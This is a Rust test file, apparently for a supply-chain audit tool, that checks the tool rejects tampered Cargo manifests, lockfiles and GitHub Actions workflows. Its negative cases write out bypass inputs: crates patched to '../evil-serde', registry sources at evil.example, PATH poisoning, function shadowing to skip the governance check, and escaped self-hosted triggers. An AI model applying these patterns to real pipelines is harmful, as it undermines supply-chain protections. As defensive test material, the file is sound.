        root_orig.replacen(
            "serde_json = { version = \"1\", features = [\"preserve_order\", \"arbitrary_precision\", \"raw_value\"] }",
            "serde_json = { version = \"1\", default-features = false, features = [\"preserve_order\", \"arbitrary_precision\", \"raw_value\"] }",
            1,
        ),
        root_orig.replacen(
            "serde_json = { version = \"1\", features = [\"preserve_order\", \"arbitrary_precision\", \"raw_value\"] }",
            "serde_json = { version = \"1\", features = [\"preserve_order\", \"arbitrary_precision\", \"raw_value\", \"unbounded_depth\"] }",
            1,
        ),
        format!("{root_orig}\n[\"\\u0070atch\".crates-io]\nserde = {{ path = \"../evil-serde\" }}\n"),
    ] {
        assert_ne!(bad_root, root_orig);
        fs::write(p4.join("Cargo.toml"), &bad_root).unwrap();
        let er = audit_supply_chain(&p4);
        assert!(
            er.iter().any(|e| e.contains("root Cargo.toml")),
            "disallowed root Cargo.toml mutation must be rejected:\n{bad_root}\ngot: {er:#?}"
        );
    }
    fs::write(p4.join("Cargo.toml"), &root_orig).unwrap();
    fs::create_dir_all(p4.join(".cargo")).unwrap();
    fs::write(
        p4.join(".cargo/config.toml"),
        "[source.crates-io]\nreplace-with = \"vendored-sources\"\n",
    )
    .unwrap();
    let ec = audit_supply_chain(&p4);
    assert!(
        ec.iter().any(|e| e.contains(".cargo/config.toml")),
        "`.cargo/config.toml` source replacement must be rejected: {ec:#?}"
    );

    // POS 5: 멤버 크레이트 죽은 Cargo.lock, 주석 플래그, 세부·대상 인용 의존성 표, xworkspace·인라인 버전·피처 재분기 차단
    let p5 = tmp_base.join("pos_member_manifest_variants");
    copy_fixture(&real_root, &p5);
    fs::write(p5.join("crates/klaw-sem/Cargo.lock"), "# dead lock\n").unwrap();
    assert!(
        audit_supply_chain(&p5)
            .iter()
            .any(|e| e.contains("dead member lockfile")),
        "dead member Cargo.lock must be rejected"
    );
    fs::remove_file(p5.join("crates/klaw-sem/Cargo.lock")).unwrap();

    let impact_orig = fs::read_to_string(p5.join("crates/klaw-impact/Cargo.toml")).unwrap();
    let commented = impact_orig
        .replacen("publish = false\n", "# publish = false\n", 1)
        .replacen(
            "rust-version = \"1.100\"\n",
            "# rust-version = \"1.100\"\n",
            1,
        )
        .replacen("autobins = false\n", "# autobins = false\n", 1);
    assert_ne!(commented, impact_orig);
    fs::write(p5.join("crates/klaw-impact/Cargo.toml"), &commented).unwrap();
    let e5a = audit_supply_chain(&p5);
    assert!(e5a.iter().any(|e| e.contains("publish = false")));
    assert!(e5a.iter().any(|e| e.contains("rust-version = \"1.100\"")));
    assert!(e5a.iter().any(|e| e.contains("autobins = false")));

    for bad_table in [
        "[dependencies.serde]\nversion = \"1.0\"\n",
        "[\"dependencies\".\"regex\"]\nversion = \"1\"\n",
        "[ 'dependencies' . regex ]\nversion = \"1\"\n",
        "[target.'cfg(unix)'.dependencies]\nlibc = \"0.2\"\n",
        "[\"target\".\"cfg(unix)\".\"dependencies\"]\nlibc = \"0.2\"\n",
        "[patch.crates-io]\nserde = { path = \"../evil\" }\n",
    ] {
        fs::write(
            p5.join("crates/klaw-impact/Cargo.toml"),
            format!("{impact_orig}\n{bad_table}"),
        )
        .unwrap();
        let et = audit_supply_chain(&p5);
        assert!(
            et.iter().any(|e| e.contains("disallowed dependency table")),
            "disallowed table `{bad_table}` must be rejected: {et:#?}"
        );
    }

    for mutated_manifest in [
        format!("{impact_orig}\nrayon = {{ version = \"1\", xworkspace = true }}\n"),
        format!("{impact_orig}\nrayon = {{ version = \"1\", package = \"workspace=true\" }}\n"),
        format!("{impact_orig}\nserde = {{ workspace = true, version = \"1\" }}\n"),
        format!("{impact_orig}\nserde_json = {{ workspace = true, default-features = false }}\n"),
        impact_orig.replacen("serde.workspace = true", "serde.workspace = \"true\"", 1),
        impact_orig.replacen("serde_json.workspace = true", "serde_json = \"1\"", 1),
        format!("{impact_orig}\n[\"dependencies\"]\nrayon = \"1.0\"\n"),
        format!("dependencies.rayon = \"1.0\"\n{impact_orig}"),
    ] {
        fs::write(p5.join("crates/klaw-impact/Cargo.toml"), &mutated_manifest).unwrap();
        let ed = audit_supply_chain(&p5);
        assert!(
            ed.iter()
                .any(|e| e.contains("non-workspace dependency")
                    || e.contains("disallowed dependency")),
            "non-workspace dependency mutation must be rejected:\n{mutated_manifest}\ngot: {ed:#?}"
        );
    }

    let valid_quoted = impact_orig
        .replacen("publish = false", "\"publish\" = false", 1)
        .replacen(
            "serde.workspace = true",
            "\"serde\" = { \"workspace\" = true }",
            1,
        );
    assert_ne!(valid_quoted, impact_orig);
    fs::write(p5.join("crates/klaw-impact/Cargo.toml"), &valid_quoted).unwrap();
    let e_valid_quoted = audit_supply_chain(&p5);
    assert!(
        e_valid_quoted.is_empty(),
        "semantically valid quoted workspace inheritance must pass audit: {e_valid_quoted:#?}"
    );

    // POS 6 (klaw-verify#205 validNB-2): root Cargo.lock integrity — registry entries must use the
    // crates.io registry source with a 64-hex checksum, git entries must stay pinned to the manifest
    // tag/rev, and source-less entries may only be workspace members (no internal patch/path entry).
    let p6 = tmp_base.join("pos_lock_integrity");
    copy_fixture(&real_root, &p6);
    let lock_orig = fs::read_to_string(p6.join("Cargo.lock")).unwrap();
    let roxmltree_registry = "source = \"registry+https://github.com/rust-lang/crates.io-index\"\nchecksum = \"4a9cd7b33b8883867a277a43930e18c9ba8a6e0c4950fddc95e4bab50609787a\"";
    assert!(
        lock_orig.contains(roxmltree_registry),
        "Cargo.lock fixture must contain the roxmltree crates.io registry entry"
    );
    let valid_extra_pkg = "[[package]]\nname = \"lock-probe-ok\"\nversion = \"0.1.0\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\nchecksum = \"0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\"\n";
    fs::write(
        p6.join("Cargo.lock"),
        format!("{lock_orig}\n{valid_extra_pkg}"),
    )
    .unwrap();
    let e6_ok = audit_supply_chain(&p6);
    assert!(
        e6_ok.is_empty(),
        "valid crates.io registry lock entry with a 64-hex checksum must pass audit: {e6_ok:#?}"
    );

    let bad_locks: Vec<(&str, String)> = vec![
        (
            "missing checksum",
            lock_orig.replacen(
                "checksum = \"4a9cd7b33b8883867a277a43930e18c9ba8a6e0c4950fddc95e4bab50609787a\"\n",
                "",
                1,
            ),
        ),
        (
            "malformed checksum",
            lock_orig.replacen(
                "4a9cd7b33b8883867a277a43930e18c9ba8a6e0c4950fddc95e4bab50609787a",
                "4a9cd7b33b888386",
                1,
            ),
        ),
        (
            "non-crates.io registry source",
            lock_orig.replacen(
                roxmltree_registry,
                "source = \"registry+https://evil.example/index\"\nchecksum = \"4a9cd7b33b8883867a277a43930e18c9ba8a6e0c4950fddc95e4bab50609787a\"",
                1,
            ),
        ),
        (
            "unpinned git source for registry package",
            lock_orig.replacen(
                roxmltree_registry,
                "source = \"git+https://evil.example/roxmltree?tag=v1#0123456789abcdef0123456789abcdef01234567\"",
                1,
            ),
        ),
        (
            "internal patch entry (registry source stripped)",
            lock_orig.replacen(&format!("{roxmltree_registry}\n"), "", 1),
        ),
        (
            "injected source-less non-member package",
            format!("{lock_orig}\n[[package]]\nname = \"serde-injected\"\nversion = \"1.0.999\"\n"),
        ),
        (
            "pinned git tag tampered",
            lock_orig.replacen("?tag=v1.0.0#", "?tag=v1.0.9#", 1),
        ),
        (
            "pinned git commit truncated",
            lock_orig.replacen(
                "?tag=v1.0.0#e306db9d48a75a3acb31eee8856f19605e1f319a",
                "?tag=v1.0.0#e306db9d",
                1,
            ),
        ),
    ];
    for (label, mutated) in bad_locks {
        assert_ne!(
            mutated.as_str(),
            lock_orig,
            "lock NEG `{label}` mutation must not be a no-op"
        );
        fs::write(p6.join("Cargo.lock"), &mutated).unwrap();
        let e = audit_supply_chain(&p6);
        assert!(
            e.iter().any(|x| x.contains("Cargo.lock")),
            "lock NEG `{label}` expected a Cargo.lock error, got {e:#?}"
        );
    }
    fs::write(p6.join("Cargo.lock"), &lock_orig).unwrap();
    let e6_restored = audit_supply_chain(&p6);
    assert!(
        e6_restored.is_empty(),
        "restored Cargo.lock must pass audit: {e6_restored:#?}"
    );

    let _ = fs::remove_dir_all(&tmp_base);
}

#[test]
fn inv10_ci_gov_cache_key_matches_rev_prefix_controls() {
    let real_root = workspace_root();
    let baseline_errs = audit_supply_chain(&real_root);
    assert!(
        baseline_errs.is_empty(),
        "workspace root failed supply-chain audit: {baseline_errs:#?}"
    );

    let tmp_base =
        std::env::temp_dir().join(format!("klaw_verify_sc_inv10_cache_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp_base);
    let p = tmp_base.join("cache_key_controls");
    copy_fixture(&real_root, &p);

    let ci_original = fs::read_to_string(real_root.join(".github/workflows/ci.yml")).unwrap();
    let rev = "279ada60fc04653824f82a2191eab00d3f2f5e2d";
    let key_line = "          key: klaw-gov-279ada60fc04";
    let key_value = "klaw-gov-279ada60fc04";
    let expected_key = format!("klaw-gov-{}", &rev[..12]);
    assert_eq!(expected_key, key_value);
    assert_eq!(
        ci_original.matches(rev).count(),
        1,
        "ci.yml must carry exactly one klaw-gov --rev pin"
    );
    assert_eq!(
        ci_original.matches(key_value).count(),
        1,
        "ci.yml must carry exactly one klaw-gov cache key"
    );

    // POS-1: baseline fixture passes.
    let clean = audit_supply_chain(&p);
    assert!(
        clean.is_empty(),
        "baseline fixture must pass audit: {clean:#?}"
    );

    // POS-2: quoted scalar and flow mapping normalize to the same cache key value.
    for (label, mutated) in [
        (
            "double-quoted-value",
            ci_original.replacen(key_value, "\"klaw-gov-279ada60fc04\"", 1),
        ),
        (
            "single-quoted-value",
            ci_original.replacen(key_value, "'klaw-gov-279ada60fc04'", 1),
        ),
        (
            "flow-with-mapping",
            ci_original.replacen(
                "        with:\n          key: klaw-gov-279ada60fc04",
                "        with: { key: klaw-gov-279ada60fc04 }",
                1,
            ),
        ),
    ] {
        assert_ne!(mutated, ci_original, "POS `{label}` mutation did not apply");
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let e = audit_supply_chain(&p);
        assert!(e.is_empty(), "POS `{label}` must pass audit: {e:#?}");
    }

    // POS-3: moving the --rev pin and the 12-char key prefix together passes:
    // the gate derives the expected key from the pinned rev instead of a hardcoded literal.
    let moved_rev = "0123456789abcdef0123456789abcdef01234567";
    let moved_pair =
        ci_original
            .replacen(rev, moved_rev, 1)
            .replacen(key_value, "klaw-gov-0123456789ab", 1);
    assert_ne!(moved_pair, ci_original);
    assert_eq!(moved_pair.matches(moved_rev).count(), 1);
    assert!(moved_pair.contains("key: klaw-gov-0123456789ab"));
    fs::write(p.join(".github/workflows/ci.yml"), &moved_pair).unwrap();
    let e_pair = audit_supply_chain(&p);
    assert!(
        e_pair.is_empty(),
        "POS moved rev+key pair must pass audit: {e_pair:#?}"
    );

    // POS-4: repeating the `klaw-gov` install line with the same 40-hex `--rev` pin is not
    // a conflict (positive contrast for `conflicting-gov-rev-pins` below).
    let install_line = format!(
        "        run: cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev {rev} klaw-gov\n"
    );
    assert!(ci_original.contains(&install_line));
    let duplicate_same_rev = ci_original.replacen(
        &install_line,
        &format!(
            "        run: |\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev {rev} klaw-gov\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev {rev} klaw-gov\n"
        ),
        1,
    );
    assert_ne!(duplicate_same_rev, ci_original);
    fs::write(p.join(".github/workflows/ci.yml"), &duplicate_same_rev).unwrap();
    let e_dup = audit_supply_chain(&p);
    assert!(
        e_dup.is_empty(),
        "POS duplicate identical `--rev` install must pass audit: {e_dup:#?}"
    );

    // NEG: any disagreement between the governance rust-cache key and the pinned rev prefix fails.
    let check_cache_uses =
        "      - uses: Swatinem/rust-cache@d1527c8f67ef9af357290475d4af4b0fab8f12e0 # v2\n";
    let gov_cache_with = "        with:\n          key: klaw-gov-279ada60fc04\n";
    let gov_cache_step = "      - uses: Swatinem/rust-cache@d1527c8f67ef9af357290475d4af4b0fab8f12e0 # v2\n        with:\n          key: klaw-gov-279ada60fc04\n";
    assert!(ci_original.contains(check_cache_uses));
    assert!(ci_original.contains(gov_cache_with));
    assert!(ci_original.contains(gov_cache_step));
    let moved_key_to_check_job = ci_original.replacen(gov_cache_with, "", 1).replacen(
        check_cache_uses,
        &format!("{check_cache_uses}        with:\n          key: klaw-gov-279ada60fc04\n"),
        1,
    );
    assert_ne!(moved_key_to_check_job, ci_original);
    // Two install lines pinned to different 40-hex `--rev` values must be rejected by the
    // `conflicting klaw-gov --rev pins` branch, naming both pins.
    let conflicting_pins = ci_original.replacen(
        &install_line,
        &format!(
            "        run: |\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev {rev} klaw-gov\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev {moved_rev} klaw-gov\n"
        ),
        1,
    );
    assert_ne!(conflicting_pins, ci_original);
    assert!(conflicting_pins.contains(moved_rev));
    let mismatch_msg = "must equal the `klaw-gov` `--rev` 12-char prefix";
    let neg_cases: Vec<(&str, String, &str)> = vec![
        (
            "stale-old-prefix",
            ci_original.replacen(key_value, "klaw-gov-928209874929", 1),
            mismatch_msg,
        ),
        (
            "one-char-off-prefix",
            ci_original.replacen(key_value, "klaw-gov-279ada60fc05", 1),
            mismatch_msg,
        ),
        (
            "short-prefix",
            ci_original.replacen(key_value, "klaw-gov-279ada60fc0", 1),
            mismatch_msg,
        ),
        (
            "full-40-hex-key",
            ci_original.replacen(
                key_value,
                "klaw-gov-279ada60fc04653824f82a2191eab00d3f2f5e2d",
                1,
            ),
            mismatch_msg,
        ),
        (
            "empty-key",
            ci_original.replacen(key_line, "          key:", 1),
            mismatch_msg,
        ),
        (
            "case-variant-key-name",
            ci_original.replacen(key_line, "          Key: klaw-gov-279ada60fc04", 1),
            "malformed `with.key` mapping",
        ),
        (
            "missing-key-line",
            ci_original.replacen(gov_cache_with, "", 1),
            "step must set `with.key:",
        ),
        (
            "commented-out-key",
            ci_original.replacen(key_line, "          # key: klaw-gov-279ada60fc04", 1),
            "step must set `with.key:",
        ),
        (
            "duplicate-key",
            ci_original.replacen(
                &format!("{key_line}\n"),
                "          key: klaw-gov-279ada60fc04\n          key: klaw-gov-928209874929\n",
                1,
            ),
            "duplicate `with.key` on governance job",
        ),
        (
            "key-outside-with",
            ci_original.replacen(gov_cache_with, "        key: klaw-gov-279ada60fc04\n", 1),
            "malformed `with.key` mapping",
        ),
        (
            "key-under-env",
            ci_original.replacen(
                gov_cache_with,
                "        env:\n          key: klaw-gov-279ada60fc04\n",
                1,
            ),
            "malformed `with.key` mapping",
        ),
        (
            "with-before-uses-mismatch",
            ci_original.replacen(
                gov_cache_step,
                "      - with:\n          key: klaw-gov-928209874929\n        uses: Swatinem/rust-cache@d1527c8f67ef9af357290475d4af4b0fab8f12e0 # v2\n",
                1,
            ),
            mismatch_msg,
        ),
        (
            "flow-with-mismatch",
            ci_original.replacen(
                gov_cache_with,
                "        with: { key: klaw-gov-928209874929 }\n",
                1,
            ),
            mismatch_msg,
        ),
        (
            "rev-only-moved",
            ci_original.replacen(rev, moved_rev, 1),
            mismatch_msg,
        ),
        (
            "key-only-moved",
            ci_original.replacen(key_value, "klaw-gov-0123456789ab", 1),
            mismatch_msg,
        ),
        (
            "key-moved-to-check-job",
            moved_key_to_check_job,
            "step must set `with.key:",
        ),
        (
            "governance-cache-step-removed",
            ci_original.replacen(gov_cache_step, "", 1),
            "governance job must include a `Swatinem/rust-cache` step with `with.key:",
        ),
        (
            "conflicting-gov-rev-pins",
            conflicting_pins,
            "conflicting `klaw-gov` `--rev` pins",
        ),
    ];
    for (label, mutated, want) in &neg_cases {
        assert_ne!(
            *mutated, ci_original,
            "NEG `{label}` mutation did not apply"
        );
        fs::write(p.join(".github/workflows/ci.yml"), mutated).unwrap();
        let e = audit_supply_chain(&p);
        let matched = match *label {
            // Label branch: the pin-conflict gate itself (not the cache-key gate) must fire and
            // name both conflicting 40-hex pins.
            "conflicting-gov-rev-pins" => e
                .iter()
                .any(|x| x.contains(want) && x.contains(&format!("(`{rev}` vs `{moved_rev}`)"))),
            _ => e
                .iter()
                .any(|x| x.contains("Swatinem/rust-cache") && x.contains(want)),
        };
        assert!(
            matched,
            "NEG `{label}` must fail its gate with `{want}`: {e:#?}"
        );
    }

    // POS-5: restoring the baseline makes the fixture pass again.
    fs::write(p.join(".github/workflows/ci.yml"), &ci_original).unwrap();
    let restored = audit_supply_chain(&p);
    assert!(
        restored.is_empty(),
        "restored baseline must pass audit: {restored:#?}"
    );

    let _ = fs::remove_dir_all(&tmp_base);
}

#[test]
fn inv10_shell_control_operator_simple_execution_controls() {
    let real_root = workspace_root();
    let errs = audit_supply_chain(&real_root);
    assert!(errs.is_empty(), "clean tree must pass: {errs:#?}");

    let tmp_base =
        std::env::temp_dir().join(format!("klaw_verify_sc_inv10_shell_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp_base);
    let ci_original = fs::read_to_string(real_root.join(".github/workflows/ci.yml")).unwrap();
    let install_line = "cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 279ada60fc04653824f82a2191eab00d3f2f5e2d klaw-gov";
    let supply_line = "klaw-gov supply-chain-check --root .";
    assert!(ci_original.contains(install_line));
    assert!(ci_original.contains(supply_line));

    // POS: 정상 ci.yml은 `if ...; then ... fi` 블록 뒤에 단독 `supply-chain-check` 줄을 두므로 통과한다.
    // NEG: 조건부/단락/블록/부정/다중행/히어독/따옴표/백슬래시 연속으로 klaw-gov 실행을 숨기면 거부한다.
    let supply_bypasses = [
        "true || klaw-gov supply-chain-check --root .",
        "if true; then :; else klaw-gov supply-chain-check --root .; fi",
        "false && klaw-gov supply-chain-check --root .; true",
        "false && klaw-gov supply-chain-check --root .",
        "! klaw-gov supply-chain-check --root .",
        "klaw-gov supply-chain-check --root . && true",
        "if false; then\n            klaw-gov supply-chain-check --root .\n          fi",
        "cat <<'EOF'\n            klaw-gov supply-chain-check --root .\n          EOF",
        "echo \"\n            klaw-gov supply-chain-check --root .\n          \"",
        "echo ok \\\n            klaw-gov supply-chain-check --root .",
    ];
    for (i, bypass) in supply_bypasses.iter().enumerate() {
        let p = tmp_base.join(format!("supply_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(supply_line, bypass, 1);
        assert_ne!(mutated, ci_original, "mutation {i} did not apply");
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            !errs.is_empty() && errs.iter().any(|e| e.contains("klaw-gov")),
            "supply-chain bypass `{bypass}` must be rejected naming klaw-gov: {errs:#?}"
        );
    }
    for (i, bypass) in supply_bypasses[..6].iter().enumerate() {
        let p = tmp_base.join(format!("supply_reason_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(supply_line, bypass, 1);
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("standalone simple command")),
            "conditional supply bypass `{bypass}` must be rejected as non-simple: {errs:#?}"
        );
    }

    for (i, install_bypass) in [
        format!("false && {install_line}"),
        format!("true || {install_line}"),
        format!("{install_line} && true"),
        format!("if true; then :; else {install_line}; fi"),
    ]
    .iter()
    .enumerate()
    {
        let p = tmp_base.join(format!("install_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(install_line, install_bypass, 1);
        assert_ne!(mutated, ci_original, "install mutation {i} did not apply");
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("standalone simple command")),
            "conditional install `{install_bypass}` must be rejected as non-simple: {errs:#?}"
        );
    }

    // NEG (Round 3 validNB-1): 선행 `exit 0`·`exec true`·미호출 함수 정의·`klaw-gov()`/`cargo()` 함수 섀도잉·`PATH` 오염 차단
    let reachability_supply_bypasses = [
        "exit 0\n          klaw-gov supply-chain-check --root .",
        "if true; then exit 0; fi\n          klaw-gov supply-chain-check --root .",
        "exec true\n          klaw-gov supply-chain-check --root .",
        "never() {\n            klaw-gov supply-chain-check --root .\n          }",
        "never()\n          {\n            klaw-gov supply-chain-check --root .\n          }",
        "function never {\n            klaw-gov supply-chain-check --root .\n          }",
        "klaw-gov() { true; }\n          klaw-gov supply-chain-check --root .",
        "function klaw-gov { true; }\n          klaw-gov supply-chain-check --root .",
        "klaw-gov()(:)\n          klaw-gov supply-chain-check --root .",
        "PATH=/tmp/fake:$PATH\n          klaw-gov supply-chain-check --root .",
        "export PATH=/tmp/fake:$PATH\n          klaw-gov supply-chain-check --root .",
    ];
    for (i, bypass) in reachability_supply_bypasses.iter().enumerate() {
        let p = tmp_base.join(format!("reach_supply_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(supply_line, bypass, 1);
        assert_ne!(
            mutated, ci_original,
            "reachability mutation {i} did not apply"
        );
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("standalone simple command"))
                && errs
                    .iter()
                    .any(|e| e.contains("governance job must invoke `klaw-gov supply-chain-check`")),
            "reachability/shadowing bypass `{bypass}` must fail both standalone and invocation gates: {errs:#?}"
        );
    }

    for (i, install_reach_bypass) in [
        format!("|\n          exit 0\n          {install_line}"),
        format!("|\n          exec true\n          {install_line}"),
        format!("|\n          cargo() {{ true; }}\n          {install_line}"),
        format!("|\n          never() {{\n            {install_line}\n          }}"),
    ]
    .iter()
    .enumerate()
    {
        let p = tmp_base.join(format!("reach_install_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(
            &format!("run: {install_line}"),
            &format!("run: {install_reach_bypass}"),
            1,
        );
        assert_ne!(mutated, ci_original);
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("standalone simple command"))
                && errs
                    .iter()
                    .any(|e| e.contains("`klaw-gov` install must be pinned")),
            "install reachability/shadowing bypass `{install_reach_bypass}` must be rejected: {errs:#?}"
        );
    }

    // POS: 환경 변수 접두가 붙은 단독 단순 명령은 실제로 실행되는 명령이므로 통과한다.
    let p_ok = tmp_base.join("env_prefix_ok");
    copy_fixture(&real_root, &p_ok);
    let ok_env = ci_original.replacen(
        supply_line,
        "KLAW_LOG=info klaw-gov supply-chain-check --root .",
        1,
    );
    assert_ne!(ok_env, ci_original);
    fs::write(p_ok.join(".github/workflows/ci.yml"), &ok_env).unwrap();
    let errs_ok = audit_supply_chain(&p_ok);
    assert!(
        errs_ok.is_empty(),
        "simple env-prefixed supply-chain-check must pass: {errs_ok:#?}"
    );

    let _ = fs::remove_dir_all(&tmp_base);
}

#[test]
fn inv10_yaml_escape_and_reusable_workflow_scan_controls() {
    let real_root = workspace_root();
    let errs = audit_supply_chain(&real_root);
    assert!(errs.is_empty(), "clean tree must pass: {errs:#?}");

    let tmp_base =
        std::env::temp_dir().join(format!("klaw_verify_sc_inv10_yaml_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp_base);
    let ci_original = fs::read_to_string(real_root.join(".github/workflows/ci.yml")).unwrap();

    let reusable_cpu = "name: ReusableCPU\non:\n  workflow_call:\npermissions:\n  contents: read\njobs:\n  c:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n";
    let reusable_gpu = "name: ReusableGPU\non:\n  workflow_call:\npermissions:\n  contents: read\njobs:\n  g:\n    runs-on: [self-hosted, klaw-gpu]\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n";

    // POS: PR 워크플로가 호출하는 로컬 reusable workflow가 GitHub-hosted면 통과한다.
    let p_pos = tmp_base.join("reusable_cpu_ok");
    copy_fixture(&real_root, &p_pos);
    fs::write(
        p_pos.join(".github/workflows/reusable-cpu.yml"),
        reusable_cpu,
    )
    .unwrap();
    let mut ci_call_cpu = ci_original.clone();
    ci_call_cpu.push_str("  callcpu:\n    uses: ./.github/workflows/reusable-cpu.yml\n");
    fs::write(p_pos.join(".github/workflows/ci.yml"), &ci_call_cpu).unwrap();
    let e_ok = audit_supply_chain(&p_pos);
    assert!(
        e_ok.is_empty(),
        "GitHub-hosted reusable workflow call from PR must pass: {e_ok:#?}"
    );

    // NEG: YAML 큰따옴표 스칼라 이스케이프(\u, \U, \x)로 self-hosted·pull_request_target을 우회하면 거부한다.
    let esc_self = "name: EscSelf\non:\n  pull_request:\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: \"self\\u002dhosted\"\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n";
    for (tag, wf) in [
        ("esc_self_u", esc_self.to_string()),
        (
            "esc_self_big_u",
            esc_self.replace("self\\u002dhosted", "self\\U0000002dhosted"),
        ),
        (
            "esc_self_x",
            esc_self.replace("self\\u002dhosted", "self\\x2dhosted"),
        ),
    ] {
        let p = tmp_base.join(tag);
        copy_fixture(&real_root, &p);
        fs::write(p.join(".github/workflows/esc-self.yml"), &wf).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter()
                .any(|e| e.contains("esc-self.yml") && e.contains("self-hosted")),
            "{tag}: escaped self-hosted PR workflow must be rejected: {errs:#?}"
        );
    }

    for (tag, on_line) in [
        ("esc_on_u", "on: \"pull_request\\u005ftarget\""),
        (
            "esc_on_flow_array",
            "on: [push, \"pull_request\\u005ftarget\"]",
        ),
    ] {
        let wf = format!(
            "name: EscOn\n{on_line}\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n"
        );
        let p = tmp_base.join(tag);
        copy_fixture(&real_root, &p);
        fs::write(p.join(".github/workflows/esc-on.yml"), &wf).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter()
                .any(|e| e.contains("esc-on.yml") && e.contains("pull_request_target")),
            "{tag}: escaped pull_request_target must be rejected: {errs:#?}"
        );
    }

    // NEG: PR 워크플로가 self-hosted 로컬 reusable workflow를 직접/이스케이프 경로로 호출하면 거부한다.
    for (tag, uses_value, expect_self_hosted_call) in [
        (
            "reusable_direct",
            "\"./.github/workflows/reusable-gpu.yml\"",
            true,
        ),
        (
            "reusable_quoted_escape",
            "\"./.github/workflows/reusable\\u002dgpu.yml\"",
            true,
        ),
        (
            "reusable_plain_escape_not_decoded",
            "./.github/workflows/reusable\\u002dgpu.yml",
            false,
        ),
    ] {
        let p = tmp_base.join(tag);
        copy_fixture(&real_root, &p);
        fs::write(p.join(".github/workflows/reusable-gpu.yml"), reusable_gpu).unwrap();
        let mut ci_call = ci_original.clone();
        ci_call.push_str(&format!("  callgpu:\n    uses: {uses_value}\n"));
        fs::write(p.join(".github/workflows/ci.yml"), &ci_call).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            !errs.is_empty(),
            "{tag}: PR calling self-hosted reusable workflow must be rejected"
        );
        if expect_self_hosted_call {
            assert!(
                errs.iter().any(|e| {
                    e.contains("PR-triggered workflow calls self-hosted")
                        && e.contains("reusable-gpu.yml")
                }),
                "{tag}: expected call-graph rejection naming reusable-gpu.yml: {errs:#?}"
            );
        } else {
            assert!(
                errs.iter()
                    .any(|e| e.contains("reusable-gpu.yml") || e.contains("reusable\\u002dgpu.yml")),
                "{tag}: expected missing/naming rejection: {errs:#?}"
            );
        }
    }

    // NEG: 간접 호출(PR -> reusable-a -> reusable-gpu)도 호출 그래프로 추적해 거부한다.
    let reusable_mid = "name: ReusableMid\non:\n  workflow_call:\npermissions:\n  contents: read\njobs:\n  callgpu:\n    uses: ./.github/workflows/reusable-gpu.yml\n";
    {
        let p = tmp_base.join("reusable_transitive");
        copy_fixture(&real_root, &p);
        fs::write(p.join(".github/workflows/reusable-gpu.yml"), reusable_gpu).unwrap();
        fs::write(p.join(".github/workflows/reusable-mid.yml"), reusable_mid).unwrap();
        let mut ci_call = ci_original.clone();
        ci_call.push_str("  callmid:\n    uses: ./.github/workflows/reusable-mid.yml\n");
        fs::write(p.join(".github/workflows/ci.yml"), &ci_call).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| {
                e.contains("reusable-mid.yml")
                    && e.contains("PR-triggered workflow calls self-hosted")
            }),
            "transitive PR -> reusable-mid -> reusable-gpu must be rejected: {errs:#?}"
        );
    }

    // NEG: PR이 호출하는 로컬 reusable workflow 안의 secrets 참조도 차단한다.
    let reusable_sec = "name: ReusableSec\non:\n  workflow_call:\npermissions:\n  contents: read\njobs:\n  s:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n      - run: echo \"${{ secrets.MY_TOKEN }}\"\n";
    {
        let p = tmp_base.join("reusable_secrets");
        copy_fixture(&real_root, &p);
        fs::write(p.join(".github/workflows/reusable-sec.yml"), reusable_sec).unwrap();
        let mut ci_call = ci_original.clone();
        ci_call.push_str("  callsec:\n    uses: ./.github/workflows/reusable-sec.yml\n");
        fs::write(p.join(".github/workflows/ci.yml"), &ci_call).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter()
                .any(|e| e.contains("reusable-sec.yml") && e.contains("secrets.")),
            "secrets reference in PR-called reusable workflow must be rejected: {errs:#?}"
        );
    }

